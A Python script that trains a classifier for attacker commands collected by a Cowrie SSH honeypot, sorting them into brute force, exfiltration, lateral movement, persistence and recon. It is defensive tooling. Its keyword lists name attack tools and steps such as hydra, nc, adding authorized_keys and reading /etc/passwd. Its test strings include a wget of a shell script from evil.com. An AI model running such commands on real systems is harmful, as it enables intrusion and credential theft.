import os
import json
import glob
import pandas as pd
import numpy as np
from sklearn.linear_model import LogisticRegression
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.pipeline import Pipeline
from sklearn.model_selection import train_test_split
from sklearn.metrics import classification_report
import joblib

DATA_DIR = os.path.expanduser("~/ai-honeypot/ml_models/data/cowrie_logs(.json)/")
MODEL_DIR = os.path.expanduser("~/ai-honeypot/ml_models/")

# ─── Rule-based classifier (primary) ─────────────────────────────────────────

RULES = {
    "brute_force":      ["hydra", "medusa", "ncrack", "patator", "chpasswd",
                         "echo root:", "echo admin:", "enable", "config terminal"],
    "exfiltration":     ["wget ", "curl -O", "curl -o", "tftp ", "ftpget",
                         "chmod 777", "chmod +x", ".sh; sh", "rm -rf *",
                         "busybox wget", "busybox echo"],
    "lateral_movement": ["ssh ", "scp ", "ping ", "nmap ", "telnet ", "ftp ",
                         "nc ", "linuxshell", "/ip cloud"],
    "persistence":      ["authorized_keys", "mkdir .ssh", "chmod -R go=",
                         "crontab", "useradd", "adduser", "systemctl enable",
                         "ssh-rsa", ".ssh/authorized", "history -c"],
    "recon":            ["uname -a", "uname -m", "uname", "whoami", "hostname",
                         "ifconfig", "ip a", "cat /proc/cpuinfo", "cat /etc/issue",
                         "cat /etc/passwd", "free -m", "ps aux", "ps -ef", "ps | grep",
                         "netstat", "ls -la", "ls -lh", "which ls", "lscpu",
                         "w ", "top", "uptime", "df -h", "cat /proc", "find / -writable"]
}

def rule_label(cmd):
    c = cmd.lower()
    for cat in ["brute_force", "exfiltration", "lateral_movement", "persistence", "recon"]:
        for kw in RULES[cat]:
            if kw in c:
                return cat
    return "unknown"

# ─── ML model (gives confidence scores on top of rules) ──────────────────────

def extract_commands(data_dir):
    rows = []
    files = glob.glob(os.path.join(data_dir, "cowrie.json*"))
    files = [f for f in files if "Zone" not in f]
    for filepath in files:
        try:
            with open(filepath, "r", errors="ignore") as f:
                for line in f:
                    try:
                        event = json.loads(line.strip())
                        if event.get("eventid") == "cowrie.command.input":
                            cmd = event.get("input", "").strip()
                            if cmd and len(cmd) > 1:
                                rows.append(cmd)
                    except:
                        continue
        except:
            continue
    return list(set(rows))  # unique only

commands = extract_commands(DATA_DIR)
df = pd.DataFrame({"command": commands})
df["label"] = df["command"].apply(rule_label)
df = df[df["label"] != "unknown"]
print(f"Training samples: {len(df)}")
print(df["label"].value_counts())

X_train, X_test, y_train, y_test = train_test_split(
    df["command"], df["label"], test_size=0.2, random_state=42
)

pipeline = Pipeline([
    ("tfidf", TfidfVectorizer(analyzer="char_wb", ngram_range=(3, 5),
                               max_features=2000, sublinear_tf=True)),
    ("clf",   LogisticRegression(C=0.5, max_iter=1000,
                                  class_weight="balanced", random_state=42))
])
pipeline.fit(X_train, y_train)

print("\nTest Report (note: labels from rules so treat as sanity check):")
print(classification_report(y_test, pipeline.predict(X_test)))

joblib.dump(pipeline, os.path.join(MODEL_DIR, "command_classifier.pkl"))
print("Model saved!")

# ─── Hybrid classifier: rules first, ML for confidence ───────────────────────

def classify(cmd):
    rule = rule_label(cmd)
    proba = pipeline.predict_proba([cmd])[0]
    confidence = round(float(max(proba)) * 100, 1)
    classes = pipeline.classes_.tolist()

    if rule != "unknown":
        return {"label": rule, "confidence": confidence, "source": "rule+ml"}
    else:
        ml_label = classes[np.argmax(proba)]
        return {"label": ml_label, "confidence": confidence, "source": "ml_only"}

# Sanity check
test_commands = [
    "whoami", "wget http://evil.com/shell.sh",
    "crontab -e", "ssh root@192.168.1.5",
    "hydra -l root -P pass.txt", "ping 10.0.0.1",
    "useradd hacker", "cat /etc/passwd",
    "echo hello",   # unknown command
    "./backdoor"    # unknown command
]

print("\nHybrid classifier predictions:")
for cmd in test_commands:
    result = classify(cmd)
    print(f"  '{cmd}' -> {result['label']} ({result['confidence']}% confidence) [{result['source']}]")
